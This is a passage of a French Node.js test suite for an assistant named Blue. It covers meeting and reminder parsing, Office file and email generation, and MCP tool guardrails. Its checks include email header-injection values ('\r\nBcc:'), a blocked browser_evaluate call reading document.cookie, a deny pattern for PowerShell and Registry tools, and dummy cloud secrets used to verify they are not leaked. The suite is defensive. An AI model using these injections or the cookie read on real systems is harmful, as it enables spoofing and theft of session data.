      chk(!fauxAv.length && resteAv === 'Préviens-moi ma réunion' && troptard.passe && troptard.quand === null && Q.lire('à 15h', now).quand === j(10, 13, 15),
        'une avance sur l\'instant dit : « 10 minutes avant ma réunion de 15h » sonne à 14 h 50 (« une heure avant », « un quart d\'heure avant ») ; le texte du rappel garde « ma réunion » ; une avance qui tombe dans le passé est dite, pas devinée', { fauxAv, resteAv, troptard });
      chk(passes.every(r => r.passe && r.quand === null) && Q.lire('dans un hôtel', now).quand === null && Q.lire('d\'appeler le garage', now).quand === null && JSON.stringify(heures) === '[[9,0],[18,0],[7,30]]',
        'une heure déjà passée d\'un jour dit n\'est pas devinée ; « dans un hôtel » n\'est pas une durée ; un rappel qui revient prend l\'heure dite ou celle du moment (le soir, 18 h)', { passes, heures });
    }
  }
  console.log('═══ UNE RÉUNION, UN RENDEZ-VOUS (dans Node seul)');
  {
    /* le propriétaire, 13/11/2026 : « planifier une réunion dans Teams, ajouter un truc à mon agenda ». La phrase est lue
       sur le poste (bureau/reunion.js, les mots du temps par quand.js) ; le processus principal revoit ce que la page
       demande, puis écrit lui-même l'adresse de Teams ou le fichier .ics */
    let RV = null, Q = null; try { RV = require(path.join(__dirname, '..', 'bureau', 'reunion.js')); Q = require(path.join(__dirname, '..', 'bureau', 'quand.js')); } catch (e) { }
    if (!RV || !Q) chk(false, 'les réunions et les rendez-vous (bureau/reunion.js) se chargent');
    else {
      const now = new Date(2026, 10, 13, 10, 0).getTime(), j = (d, h, mi) => new Date(2026, 10, d, h || 0, mi || 0).getTime();
      const CAS = [
        ['Planifie une réunion Teams demain à 15h avec paul@exemple.fr et marie.durand@exemple.fr sur le budget', 'teams', 'Le budget', j(14, 15), j(14, 16), false, 'paul@exemple.fr,marie.durand@exemple.fr'],
        ['Ajoute à mon agenda : dentiste vendredi à 14h', 'agenda', 'Dentiste', j(20, 14), j(20, 15), false, ''],
        ['Ajoute un rendez-vous demain à 10h chez le coiffeur', 'agenda', 'Rendez-vous chez le coiffeur', j(14, 10), j(14, 11), false, ''],
        ['Mets dans mon calendrier le déjeuner avec Paul jeudi à 12h30', 'agenda', 'Déjeuner avec Paul', j(19, 12, 30), j(19, 13, 30), false, ''],
        ['Bloque-moi un créneau jeudi de 14h à 16h pour le rapport', 'agenda', 'Le rapport', j(19, 14), j(19, 16), false, ''],
        ['Organise une visio avec l\'équipe lundi à 10h pendant 45 minutes', 'teams', 'Visio avec l\'équipe', j(16, 10), j(16, 10, 45), false, ''],
        ['Peux-tu planifier un point Teams avec paul@exemple.fr jeudi à 9h30 ?', 'teams', 'Point', j(19, 9, 30), j(19, 10, 30), false, 'paul@exemple.fr'],
        ['Crée une réunion d\'une heure et demie mardi à 9h au sujet du recrutement', 'agenda', 'Le recrutement', j(17, 9), j(17, 10, 30), false, ''],
        ['Ajoute à mon agenda : congés le 24 décembre', 'agenda', 'Congés', new Date(2026, 11, 24).getTime(), new Date(2026, 11, 25).getTime(), true, ''],
        ['Programme une réunion dans 10 minutes', 'agenda', 'Réunion', now + 6e5, now + 6e5 + 36e5, false, '']];
      const vu = t => { const r = RV.lire(t, Q, now); return r && [r.quoi, r.sujet, r.debut, r.fin, r.journee, r.invites.join(), r.manque].join('|'); };
      const faux = CAS.filter(c => vu(c[0]) !== c.slice(1).concat([null]).join('|')).map(c => [c[0], vu(c[0])]);
      /* l'affaire d'un autre outil, ou de personne */
      const pris = ['Programme un rappel pour la réunion de 15h', 'Crée un fichier réunion.txt avec bonjour', 'Mets le point sur la table', 'Quand est ma prochaine réunion ?', 'Rappelle-moi la réunion de demain', 'Crée un dossier Réunions', 'Dans Outlook, crée une réunion demain', 'Note que la réunion est reportée'].filter(t => RV.lire(t, Q, now));
      const manques = ['Planifie une réunion Teams lundi', 'Planifie une réunion', 'Ajoute un rendez-vous aujourd\'hui à 8h'].map(t => (RV.lire(t, Q, now) || {}).manque);
      const sansTeams = RV.lire(CAS[0][0], Q, now, { agenda: true }), duModele = RV.depuis({ type: 'réunion Teams', quand: 'mardi à 11h', sujet: 'recrutement', avec: 'awa@exemple.fr' }, Q, now);
      chk(!faux.length && !pris.length && manques.join() === 'heure,quand,passe' && sansTeams.quoi === 'agenda' && sansTeams.invites.length === 2
        && [duModele.quoi, duModele.sujet, duModele.debut, duModele.fin, duModele.invites.join()].join('|') === ['teams', 'Recrutement', j(17, 11), j(17, 12), 'awa@exemple.fr'].join('|'),
        'une réunion ou un rendez-vous, lus sur le poste : Teams s\'il est en ligne ou a des invités, sinon l\'agenda ; le sujet, le jour, l\'heure, une plage (« de 14h à 16h »), une durée, la journée entière ; un rappel, un fichier ou une question ne sont pas pris ; sans jour ou sans heure, il le demande', { faux, pris, manques, sansTeams: sansTeams.quoi, duModele });
      /* le processus principal : rien que ce qui a la forme d'un rendez-vous ; l'adresse de Teams, écrite par lui */
      const bon = RV.lire(CAS[0][0], Q, now), v = RV.valide(bon, now), u = new URL(RV.lienTeams(v)), brut = RV.lienTeams(RV.valide(Object.assign({}, bon, { sujet: 'Point budget & co + suite' }), now));
      const refuse = o => { try { RV.valide(Object.assign({}, bon, o), now); return false; } catch (e) { return true; } };
      const refus = [{ quoi: 'autre' }, { sujet: '' }, { sujet: 'x'.repeat(201) }, { sujet: 5 }, { fin: bon.debut }, { fin: bon.debut + 40 * 864e5 }, { debut: now - 3 * 864e5 }, { debut: 'demain' }, { invites: ['https://exemple.fr/?a=b'] }, { invites: ['paul@exemple.fr&subject=autre'] }, { invites: 'paul@exemple.fr' }, { invites: new Array(31).fill(0).map((x, i) => 'a' + i + '@exemple.fr') }].map(refuse);
      chk(u.origin === 'https://teams.microsoft.com' && u.pathname === '/l/meeting/new' && u.searchParams.get('subject') === 'Le budget' && /^\d{4}-\d\d-\d\dT\d\d:\d\d:00[+-]\d\d:\d\d$/.test(u.searchParams.get('startTime'))
        && new Date(u.searchParams.get('startTime')).getTime() === bon.debut && new Date(u.searchParams.get('endTime')).getTime() === bon.fin && u.searchParams.get('attendees') === 'paul@exemple.fr,marie.durand@exemple.fr'
        && /\?subject=Point%20budget%20%26%20co%20%2B%20suite&/.test(brut) && !/[+ ]/.test(brut) && refus.every(Boolean) && RV.valide(Object.assign({}, bon, { sujet: 'Bud\u0000get\r\nX' }), now).sujet === 'Bud get X',
        'l\'adresse de Teams, écrite par le processus principal : sa fenêtre de nouvelle réunion, le sujet, les deux heures (ISO 8601, le décalage du poste), les invités ; jamais de « + » pour une espace ; une demande qui n\'a pas la forme d\'un rendez-vous est refusée (une adresse qui n\'en est pas une, une fin avant son début, un sujet vide)', { lien: u.href, brut, refus });
      /* le fichier .ics : relu par le lecteur de Blue, il rend le même événement */
      const longue = Object.assign({}, v, { sujet: 'Comité de pilotage élargi ; budget, recrutement et déménagement des équipes de Lomé à Cotonou, premier semestre' });
      const texte = RV.ics(longue, { uid: 'essai', maintenant: now }), relu = A ? A.entre(A.lire(texte), bon.debut - 864e5, bon.debut + 864e5) : [];
      const entier = RV.ics(RV.valide(RV.lire(CAS[8][0], Q, now), now), { uid: 'entier', maintenant: now }), reluE = A ? A.entre(A.lire(entier), new Date(2026, 11, 23).getTime(), new Date(2026, 11, 26).getTime()) : [];
      chk(texte.split('\r\n').every(l => Buffer.byteLength(l) <= 75) && !/[^\r]\n/.test(texte) && /^BEGIN:VCALENDAR\r\nVERSION:2\.0\r\n/.test(texte) && /\r\nEND:VEVENT\r\nEND:VCALENDAR\r\n$/.test(texte) && /\r\nDESCRIPTION:Avec paul@exemple\.fr\\, marie\.durand@exemple\.fr\r\n/.test(texte)
        && relu.length === 1 && relu[0].titre === longue.sujet && relu[0].debut === bon.debut && relu[0].fin === bon.fin && !relu[0].journee
        && reluE.length === 1 && reluE[0].journee && reluE[0].titre === 'Congés' && reluE[0].debut === new Date(2026, 11, 24).getTime() && reluE[0].fin === new Date(2026, 11, 25).getTime(),
        'le fichier .ics d\'un rendez-vous : des lignes de 75 octets au plus, pliées, et le même événement une fois relu (un sujet long et accentué avec « ; » et « , », ses heures ; une journée entière)', { relu, reluE, lignes: texte.split('\r\n').filter(l => Buffer.byteLength(l) > 75) });
    }
  }
  console.log('═══ UN WORD, UN POWERPOINT, UN COURRIEL (dans Node seul)');
  {
    /* le propriétaire, 13/11/2026 : « continue avec le Word et le PowerPoint, envoyer un mail avec pièce jointe ». Les
       fichiers se fabriquent sur le poste (bureau/office.cjs, sans dépendance) ; le courriel se prépare
       (bureau/courriel.cjs), et c'est la messagerie de la personne qui l'envoie */
    let O = null, C = null; try { O = require(path.join(__dirname, '..', 'bureau', 'office.cjs')); C = require(path.join(__dirname, '..', 'bureau', 'courriel.cjs')); } catch (e) { }
    if (!O || !C) chk(false, 'les documents et le courriel (bureau/office.cjs, bureau/courriel.cjs) se chargent');
    else {
      const B = O.plan(MARKDOWN_ESSAI), date = new Date(2026, 10, 13, 10, 0), W = dezip(O.docx(B, { date })) || {}, doc = W['word/document.xml'] || '', num = W['word/numbering.xml'] || '';
      const style = n => (doc.match(new RegExp('<w:pStyle w:val="' + n + '"/>', 'g')) || []).length;
      chk(B.map(b => b.t + (b.n != null ? b.n : '')).join(' ') === 'h1 p h2 puce0 puce0 puce1 h2 num num h2 table p' && B[10].lignes.length === 3 && B[10].lignes[1].join('|') === 'Matériel|40 000 €'
        && Object.keys(W).join(' ') === '[Content_Types].xml _rels/.rels word/document.xml word/_rels/document.xml.rels word/styles.xml word/numbering.xml docProps/core.xml' && Object.values(W).every(bienForme)
        && style('Title') === 1 && style('Heading2') === 3 && style('ListParagraph') === 5 && /<w:pStyle w:val="Title"\/><\/w:pPr><w:r><w:t xml:space="preserve">Compte rendu du comité<\/w:t>/.test(doc)
        && /<w:rPr><w:b\/><w:bCs\/><\/w:rPr><w:t xml:space="preserve">premier semestre<\/w:t>/.test(doc) && /<w:i\/><w:iCs\/><\/w:rPr><w:t xml:space="preserve">janvier<\/w:t>/.test(doc) && /<w:ilvl w:val="1"\/><w:numId w:val="1"\/>/.test(doc)
        && (doc.match(/<w:numId w:val="2"\/>/g) || []).length === 2 && /<w:num w:numId="2"><w:abstractNumId w:val="1"\/><w:lvlOverride w:ilvl="0"><w:startOverride w:val="1"\/>/.test(num)
        && (doc.match(/<w:tr>/g) || []).length === 3 && /40 000 €/.test(doc) && /&lt;balise&gt; &amp; « guillemets »/.test(doc) && /<dc:title>Compte rendu du comité<\/dc:title>/.test(W['docProps/core.xml'] || '') && /w:styleId="Heading1"><w:name w:val="heading 1"\/>/.test(W['word/styles.xml'] || ''),
        'un document Word fabriqué sur le poste : le texte rangé en titres, paragraphes, listes (deux niveaux, une numérotée qui repart de 1) et tableau ; l\'archive et ses sept pièces, chacune un XML bien formé ; le titre, le gras, l\'italique, les caractères protégés', { blocs: B.map(b => b.t + (b.n != null ? b.n : '')).join(' '), pieces: Object.keys(W), malFormees: Object.keys(W).filter(k => !bienForme(W[k])), styles: [style('Title'), style('Heading2'), style('ListParagraph')] });
      const longue = O.plan('# Plan\n\n## Les points\n\n' + new Array(30).fill(0).map((x, i) => '- le point numéro ' + (i + 1)).join('\n')), D = O.diapositives(longue), Pz = dezip(O.pptx(B, { date })) || {}, pres = Pz['ppt/presentation.xml'] || '', typesP = Pz['[Content_Types].xml'] || '';
      const diapos = Object.keys(Pz).filter(k => /^ppt\/slides\/slide\d+\.xml$/.test(k));
      chk(diapos.length === 4 && Object.values(Pz).every(bienForme) && ['ppt/presentation.xml', 'ppt/slideMasters/slideMaster1.xml', 'ppt/slideLayouts/slideLayout1.xml', 'ppt/slideLayouts/slideLayout2.xml', 'ppt/theme/theme1.xml', 'ppt/_rels/presentation.xml.rels', 'docProps/core.xml'].every(k => !!Pz[k])
        && (pres.match(/<p:sldId /g) || []).length === 4 && (typesP.match(/presentationml\.slide\+xml/g) || []).length === 4 && diapos.every((k, i) => new RegExp('slideLayout' + (i ? 2 : 1) + '\\.xml').test(Pz[k.replace('slides/', 'slides/_rels/') + '.rels'] || ''))
        && /<p:ph type="ctrTitle"\/>[\s\S]*<a:t>Compte rendu du comité<\/a:t>[\s\S]*<a:t>Réunion du 13 novembre, salle B\.<\/a:t>/.test(Pz['ppt/slides/slide1.xml']) && /<a:t>Décisions<\/a:t>[\s\S]*b="1" dirty="0"\/><a:t>premier semestre<\/a:t>[\s\S]*<a:pPr lvl="1"\/>[\s\S]*un profil confirmé/.test(Pz['ppt/slides/slide2.xml'])
        && /<a:t>1\. Envoyer le compte rendu\.<\/a:t>/.test(Pz['ppt/slides/slide3.xml']) && /Matériel  ·  40 000 €/.test(Pz['ppt/slides/slide4.xml']) && /&lt;balise&gt; &amp;/.test(Pz['ppt/slides/slide4.xml'])
        && D.pages.length === 4 && D.pages.every(d => d.lignes.length <= 9) && D.pages.map(d => d.titre).join(' | ') === 'Les points | Les points (suite) | Les points (suite) | Les points (suite)' && O.resume(B, 'pptx') === '4 diapositives : « Compte rendu du comité », puis « Décisions », « Prochaines étapes », « Budget »',
        'une présentation PowerPoint fabriquée sur le poste : la diapositive de titre (le titre, sa première phrase), puis une par titre, ses points sur deux niveaux ; le masque, ses deux dispositions, le thème et chaque diapositive reliés, tous bien formés ; une liste trop longue se poursuit sur les suivantes', { diapos, malFormees: Object.keys(Pz).filter(k => !bienForme(Pz[k])), suite: D.pages.map(d => d.titre + ' ' + d.lignes.length), resume: O.resume(B, 'pptx') });
      /* le courriel : rien que des adresses, un objet, un texte et des fichiers désignés ; « mailto: » sans pièce jointe, un brouillon .eml avec */
      const refuse = o => { try { C.valide(Object.assign({ a: [], objet: '', corps: '', pieces: [] }, o)); return false; } catch (e) { return true; } };
      const refus = [{ a: ['pas une adresse'] }, { a: ['a@exemple.fr\r\nBcc: x@exemple.fr'] }, { a: 'a@exemple.fr' }, { objet: 5 }, { objet: 'x'.repeat(201) }, { corps: 'x'.repeat(20001) }, { pieces: [{ r: 0 }] }, { pieces: [{ r: -1, p: 'a.txt' }] }, { pieces: new Array(6).fill({ r: 0, p: 'a.txt' }) }].map(refuse);
      const m = C.valide({ a: ['paul@exemple.fr', 'Awa.Koffi+rh@exemple.fr', 'PAUL@exemple.fr'], objet: 'Compte rendu du comité de pilotage : budget, recrutement et déménagement des équipes de Lomé\r\nBcc: x@exemple.fr', corps: 'Bonjour Paul,\r\n\r\nVoici le compte rendu. À bientôt !', pieces: [{ r: 0, p: 'a.docx' }] });
      const piece = Buffer.from(O.docx(B, { date })), texte = C.eml(m, [{ nom: 'Compte rendu (novembre).docx', donnees: piece }], { borne: 'essai', date }), parties = texte.split('------=_Blue_essai');
      const decode = x => x.replace(/=\?UTF-8\?B\?([^?]*)\?=(?:\r\n )?/g, (z, b) => Buffer.from(b, 'base64').toString('utf8'));
      const enTete = n => decode((new RegExp('^' + n + ': ((?:.*)(?:\\r\\n .*)*)', 'm').exec(parties[0]) || [])[1] || '');
      const joint = Buffer.from(((parties[2] || '').split('\r\n\r\n')[1] || '').replace(/\r\n/g, ''), 'base64'), corpsDit = Buffer.from(((parties[1] || '').split('\r\n\r\n')[1] || '').replace(/\r\n/g, ''), 'base64').toString('utf8');
      chk(refus.every(Boolean) && m.a.join() === 'paul@exemple.fr,Awa.Koffi+rh@exemple.fr' && !/[\r\n]/.test(m.objet) && /^X-Unsent: 1\r\n/.test(texte) && /^To: paul@exemple\.fr,\r\n Awa\.Koffi\+rh@exemple\.fr\r\n/m.test(texte) && !/^Bcc:/m.test(texte)
        && enTete('Subject') === m.objet && /Lomé Bcc: x@exemple\.fr$/.test(m.objet) && corpsDit === 'Bonjour Paul,\r\n\r\nVoici le compte rendu. À bientôt !\r\n' && parties.length === 4 && /^--\r\n$/.test(parties[3])
        && /Content-Type: application\/vnd\.openxmlformats-officedocument\.wordprocessingml\.document;/.test(parties[2]) && /Content-Disposition: attachment;\r\n filename="Compte rendu \(novembre\)\.docx"/.test(parties[2]) && joint.equals(piece)
        && C.lien(C.valide({ a: ['paul@exemple.fr', 'awa+rh@exemple.fr'], objet: 'Point & suite', corps: 'Bonjour,\nà demain ?', pieces: [] })) === 'mailto:paul@exemple.fr,awa%2Brh@exemple.fr?subject=Point%20%26%20suite&body=Bonjour%2C%0D%0A%C3%A0%20demain%20%3F' && C.lien(C.valide({ a: [], objet: '', corps: '', pieces: [] })) === 'mailto:',
        'un courriel préparé : ce qui n\'a pas la forme d\'un message est refusé (une adresse qui porte un autre en-tête, un fichier mal désigné) ; sans pièce jointe, une adresse « mailto: » ; avec, un brouillon .eml (X-Unsent) dont l\'objet accentué, le texte et la pièce jointe se relisent à l\'identique', { refus, a: m.a, objet: enTete('Subject'), corps: corpsDit, parties: parties.length, joint: joint.length + '/' + piece.length });
    }
  }
  console.log('═══ LES SERVEURS MCP DU PILOTAGE (dans Node seul)');
  {
    /* le propriétaire, 18/11/2026 : « implémente MCP Windows pour Blue pour qu'il puisse manipuler plus facilement dans
       l'environnement Windows ; MCP pour les navigateurs Chrome et Edge ». Le client MCP (bureau/mcp.cjs) contre un faux
       serveur (verif/faux-mcp.cjs, les noms et les schémas des vrais, outils interdits compris), puis la boucle du
       pilotage avec leurs outils : ses garde-fous, ce qui n'est jamais offert ni appelé, ce qui ne part jamais */
    let M = null, P = null; try { M = require(path.join(__dirname, '..', 'bureau', 'mcp.cjs')); P = require(path.join(__dirname, '..', 'bureau', 'pilote.cjs')); } catch (e) { }
    if (!M || !P) chk(false, 'le client MCP (bureau/mcp.cjs) se charge');
    else {
      const dM = fs.mkdtempSync(path.join(os.tmpdir(), 'blue-mcp-')), jM = path.join(dM, 'journal.jsonl'), FAUX = path.join(__dirname, 'faux-mcp.cjs');
      const journalM = () => { try { return fs.readFileSync(jM, 'utf8').split('\n').filter(Boolean).map(l => JSON.parse(l)); } catch (e) { return []; } };
      /* l'environnement du poste, avec des secrets de Blue, d'AWS et d'Anthropic : aucun ne doit arriver au serveur */
      const envM = Object.assign({}, process.env, { FAUX_MCP_JOURNAL: jM, BLUE_PILOTE_CLE: 'cle-secrete', AWS_SECRET_ACCESS_KEY: 'aws-secret', ANTHROPIC_API_KEY: 'sk-secret' });
      const rL = M.reglages(['windows', 'edge', 'chrome'], dM, 'linux'), rW = M.reglages({ windows: true, edge: true }, dM, 'win32');
      const rX = M.reglages({ autre: { commande: 'x' }, 'Mauvais nom': true, perso: { commande: 'serveur-maison', arguments: ['--a'], outils: ['lire', 'ecrire'], env: { CLE_PERSO: 'v', BLUE_IA_CLE: 'non', AWS_PROFILE: 'non' } } }, dM, 'linux');
      const wSpec = rW.serveurs.find(s => s.nom === 'windows'), eSpec = rW.serveurs.find(s => s.nom === 'edge');
      chk(rL.serveurs.map(s => s.nom).join() === 'edge,chrome' && /ne marche que sous Windows/.test((rL.refus[0] || {}).raison || '')
        && !!wSpec && wSpec.commande === 'uvx' && wSpec.arguments.join(' ').startsWith('windows-mcp@0.8.9 serve --no-control --tools ') && !/PowerShell|Registry|FileSystem|Process|Clipboard|Notification/.test(wSpec.arguments.join(' ')) && wSpec.env.ANONYMIZED_TELEMETRY === 'false'
        && !!eSpec && eSpec.arguments.includes('msedge') && eSpec.arguments.includes('--no-webmcp') && eSpec.arguments.some(a => a === '@playwright/mcp@0.0.85') && eSpec.arguments[eSpec.arguments.indexOf('--user-data-dir') + 1].startsWith(dM)
        && rX.serveurs.length === 1 && rX.serveurs[0].nom === 'perso' && JSON.stringify(rX.serveurs[0].env) === '{"CLE_PERSO":"v"}' && rX.refus.length === 2,
        'les réglages « mcp » : Windows-MCP seulement sous Windows, avec la liste fermée de ses outils (ni PowerShell, ni le registre, ni les fichiers, ni les processus), sa prise de contrôle et sa télémétrie coupées ; Edge et Chrome par Playwright MCP, sans les outils des pages, leur profil dans les données de Blue ; un serveur réglé à la main avec la liste de ses outils, sans les secrets de Blue', { rL, rW: rW.serveurs.map(s => [s.nom, s.arguments]), rX });
      /* lancer sans shell, sous Windows : la recherche dans PATH, simulée sur des fichiers vides (rien n'est lancé) */
      const dW = fs.mkdtempSync(path.join(os.tmpdir(), 'blue-mcp-win-')), bin = path.join(dW, 'bin'), nodeD = path.join(dW, 'node');
      fs.mkdirSync(bin); fs.mkdirSync(path.join(nodeD, 'node_modules', 'npm', 'bin'), { recursive: true });
      for (const f of [path.join(bin, 'uvx.exe'), path.join(bin, 'outil.bat'), path.join(nodeD, 'npx.cmd'), path.join(nodeD, 'node.exe'), path.join(nodeD, 'node_modules', 'npm', 'bin', 'npx-cli.js')]) fs.writeFileSync(f, '');
      const envW = { Path: bin + ';' + nodeD, PATHEXT: '.COM;.EXE;.BAT;.CMD' };
      const lw = n => { try { return M.lancement(n, ['a'], 'win32', envW); } catch (e) { return { erreur: e.message }; } };
      const uvx = lw('uvx'), npx = lw('npx'), bat = lw('outil'), rien = lw('absent');
      chk(uvx.fichier === path.join(bin, 'uvx.exe') && uvx.args.join() === 'a' && npx.fichier === path.join(nodeD, 'node.exe') && npx.args[0] === path.join(nodeD, 'node_modules', 'npm', 'bin', 'npx-cli.js') && npx.args[1] === 'a'
        && /script de commandes, que Blue ne lance pas/.test(bat.erreur || '') && /introuvable/.test(rien.erreur || '') && M.lancement('uvx', ['a'], 'linux', {}).fichier === 'uvx',
        'lancer un serveur MCP sans shell : sous Windows, uvx.exe tel quel, npx.cmd par node.exe et son script, tout autre .cmd ou .bat refusé, une commande absente dite ; ailleurs, le système cherche la commande', { uvx, npx, bat, rien });
      try { fs.rmSync(dW, { recursive: true, force: true }); } catch (e) { }
      /* le client contre le faux Playwright MCP : la poignée de main, ses outils permis seulement, ses demandes au client
         (un ping, un échantillonnage refusé), un appel, un outil interdit jamais appelé, un appel arrêté, une réponse trop
         longue coupée, une image, la chute du serveur */
      const specE = M.reglages(['edge'], dM, 'linux').serveurs[0]; specE.commande = process.execPath; specE.arguments = [FAUX, 'navigateur'];
      const sE = M.serveur(specE, { env: envM, version: '0.1.6' });
      let dE = null; try { dE = await sE.demarrer(null, 15000); } catch (e) { dE = { erreur: e.message }; }
      const permis = (dE.outils || []).map(o => o.name).sort().join(), defsE = dE.outils ? M.definitions(specE, dE.outils) : [];
      const nav = dE.outils ? M.versClaude(await sE.appeler('browser_navigate', { url: 'https://exemple.fr/' }).catch(e => ({ content: [{ type: 'text', text: 'erreur ' + e.message }] }))) : null;
      const evalE = await sE.appeler('browser_evaluate', { function: '() => document.cookie' }).then(() => 'appelé', e => e.message);
      const acE = new AbortController(), lent = sE.appeler('browser_wait_for', { text: 'jamais' }, acE.signal); setTimeout(() => acE.abort(), 150);
      const arretE = await lent.then(() => 'fini', e => e.arret ? 'arrêté' : e.message);
      const grand = M.versClaude(await sE.appeler('browser_snapshot', { target: 'grand' }).catch(() => null)), img = M.versClaude(await sE.appeler('browser_take_screenshot', {}).catch(() => null));
      const chute = await sE.appeler('browser_click', { target: 'crash' }).then(() => 'fini', e => e.message);
      await attendre(300);
      const jE = journalM(), lanceE = jE.find(x => x.quoi === 'lance') || {}, initE = jE.find(x => x.quoi === 'initialize') || {};
      const repPing = jE.find(x => x.quoi === 'reponse-client' && x.a === 'ping') || {}, repEch = jE.find(x => x.quoi === 'reponse-client' && x.a === 'sampling') || {};
      const schemaSnap = (defsE.find(d => d.name === 'edge__browser_snapshot') || {}).input_schema || {}, schemaCap = (defsE.find(d => d.name === 'edge__browser_take_screenshot') || {}).input_schema || {};
      chk(dE.info && dE.info.protocole === '2025-06-18' && dE.info.offerts === 10 && permis === 'browser_click,browser_navigate,browser_press_key,browser_snapshot,browser_tabs,browser_take_screenshot,browser_type,browser_wait_for'
        && defsE.every(d => /^edge__browser_/.test(d.name) && /^\[Edge\] /.test(d.description) && d.input_schema.type === 'object' && !('$schema' in d.input_schema)) && !('filename' in (schemaSnap.properties || {})) && !('filename' in (schemaCap.properties || {}))
        && JSON.stringify(lanceE.secrets) === '[]' && initE.client && initE.client.name === 'Blue' && initE.version === '2025-06-18' && JSON.stringify(repPing.result) === '{}' && repEch.error && repEch.error.code === -32601
        && jE.filter(x => x.quoi === 'liste').length === 2 && !!nav && /Page URL: https:\/\/exemple\.fr\//.test(nav.contenu[0].text) && evalE === 'outil non permis : browser_evaluate' && !jE.some(x => x.quoi === 'appel' && x.outil === 'browser_evaluate'),
        'le client MCP : la poignée de main (version du protocole, Blue), les outils de la liste permise seulement (ni browser_evaluate, ni browser_file_upload), sans « filename » dans leurs schémas ; le serveur ne reçoit aucun secret de Blue, d\'AWS ni d\'Anthropic ; un ping du serveur reçoit sa réponse, un échantillonnage est refusé ; un outil interdit n\'est jamais appelé', { info: dE.info || dE, permis, secrets: lanceE.secrets, initE, repPing, repEch, nav, evalE });
      chk(arretE === 'arrêté' && jE.some(x => x.quoi === 'annule') && !!grand && grand.contenu[0].text.length <= 40100 && /coupée par Blue/.test(grand.contenu[0].text) && !!img && img.images === 1 && img.contenu.some(c => c.type === 'image' && c.source.media_type === 'image/png')
        && /s'est arrêté \(code 3\) : boum : le navigateur est tombé/.test(chute) && !sE.vivant(),
        'un appel MCP arrêté l\'est aussi pour le serveur (notifications/cancelled) ; une réponse trop longue est coupée à 40 000 caractères ; une image devient une image pour Claude ; un serveur qui tombe le dit, avec la dernière ligne de son erreur', { arretE, grand: grand && grand.contenu[0].text.length, img: img && img.images, chute, vivant: sE.vivant() });
      sE.arreter();
      /* la boucle du pilotage avec les outils de Windows-MCP et d'Edge (deux faux serveurs) : ce qui est offert à Claude,
         et les garde-fous, tour après tour */
      const specN = M.reglages(['edge'], dM, 'linux').serveurs[0]; specN.commande = process.execPath; specN.arguments = [FAUX, 'navigateur'];
      const specW = M.reglages(['windows'], dM, 'win32').serveurs[0]; specW.commande = process.execPath; specW.arguments = [FAUX, 'windows'];
      const sN = M.serveur(specN, { env: envM }), sW = M.serveur(specW, { env: envM });
      const dN = await sN.demarrer(null, 15000).catch(e => ({ erreur: e.message })), dW2 = await sW.demarrer(null, 15000).catch(e => ({ erreur: e.message }));
      const prets = [[specN, dN, sN], [specW, dW2, sW]].filter(([, d]) => d.outils).map(([spec, d, s]) => ({ spec: spec, outils: d.outils, appeler: (o, a, sg) => s.appeler(o, a, sg) }));
      const vus = [], demandes = [], autour = [];
      const ecranM = { capturer: async () => ({ media: 'image/jpeg', data: '/9j/AAAA', w: 1280, h: 800 }), agir: async () => ({ texte: 'OK' }),
        /* l'application sous un point : l'invite de commandes en [5, 5], le Bloc-notes ailleurs et au premier plan */
        destinataires: async c => { vus.push(JSON.parse(JSON.stringify(c))); return c.map(x => x.physique && x.physique[0] === 5 ? { nom: 'cmd' } : { nom: 'notepad' }); } };
      const outilM = (k, nom, entree) => ({ type: 'tool_use', id: 'toolu_m' + k, name: nom, input: entree || {} });
      const TOURS = [
        [outilM(1, 'edge__browser_navigate', { url: 'https://autorisee.exemple/' }), outilM(2, 'edge__browser_snapshot', {}), outilM(3, 'edge__browser_take_screenshot', {})],
        [outilM(4, 'edge__browser_navigate', { url: 'https://refusee.exemple/' }), outilM(5, 'edge__browser_snapshot', {})],
        [outilM(6, 'edge__browser_take_screenshot', { filename: 'capture.png' })],
        [outilM(7, 'windows__Click', { loc: [5, 5] })],
        [outilM(8, 'windows__App', { mode: 'launch_executable', executable: 'C:\\outils\\outil.exe', args: ['--tout'] })],
        [outilM(9, 'windows__App', { mode: 'launch', name: 'Invite de commandes' })],
        [outilM(10, 'windows__Type', { label: 0, text: 'Bonjour' }), outilM(11, 'windows__Shortcut', { shortcut: 'win+r' })],
        [outilM(12, 'edge__browser_evaluate', { function: '() => 1' }), outilM(13, 'windows__PowerShell', { command: 'Get-Process' })],
        [{ type: 'text', text: 'Fini.' }]
      ];
      const n0 = claude.requetes.length, nJ = journalM().length; claude.scenario = tour => TOURS[Math.min(tour, TOURS.length - 1)];
      process.env.ANTHROPIC_BASE_URL = 'http://127.0.0.1:' + fauxClaude.address().port;
      let resM = null;
      try {
        resM = await P.piloter({ tache: 'Ouvre https://autorisee.exemple/ et écris Bonjour dans le Bloc-notes', cle: 'cle-essai', url: '', modele: 'claude-opus-5-5', effort: 'medium', budget: 0, ecran: ecranM, plateforme: 'win32', progres: () => {},
          accord: async q => { demandes.push(q); return !/refusee\.exemple|invite de commandes|programme/i.test(q); }, mcp: prets, mcpAvant: m => autour.push('avant ' + m.outil), mcpApres: m => autour.push('après ' + m.outil) });
      } catch (e) { resM = { fin: 'exception', texte: e.message }; } finally { delete process.env.ANTHROPIC_BASE_URL; claude.scenario = null; }
      await attendre(300);
      const rqM = claude.requetes.slice(n0), noms = ((rqM[0] || {}).corps || {}).tools || [], sys = (((rqM[0] || {}).corps || {}).system || [])[0] || {};
      const resultat = id => { for (const r of rqM) for (const m of (r.corps.messages || [])) for (const b of (Array.isArray(m.content) ? m.content : [])) if (b.type === 'tool_result' && b.tool_use_id === id) return b; return null; };
      const texteDe = b => !b ? '' : typeof b.content === 'string' ? b.content : (b.content || []).map(c => c.text || '[' + c.type + ']').join(' ');
      const appels = journalM().slice(nJ).filter(x => x.quoi === 'appel').map(x => x.outil + (x.args.url ? ' ' + x.args.url : '') + (x.args.text ? ' ' + x.args.text : '') + (x.args.shortcut ? ' ' + x.args.shortcut : ''));
      const nomsOutils = noms.map(t => t.name || t.type);
      chk(resM.fin === 'fait' && nomsOutils.includes('edge__browser_navigate') && nomsOutils.includes('windows__Click') && nomsOutils.includes('windows__App') && !nomsOutils.some(n => /evaluate|file_upload|PowerShell|Registry/.test(n)) && nomsOutils[0] === 'computer_toolset_20260801'
        && /outils MCP, nommés « serveur__outil »/.test(sys.text || '') && !resultat('toolu_m1').is_error && /textbox "Nom"/.test(texteDe(resultat('toolu_m2'))) && (resultat('toolu_m3').content || []).some(c => c.type === 'image') && resM.captures === 2,
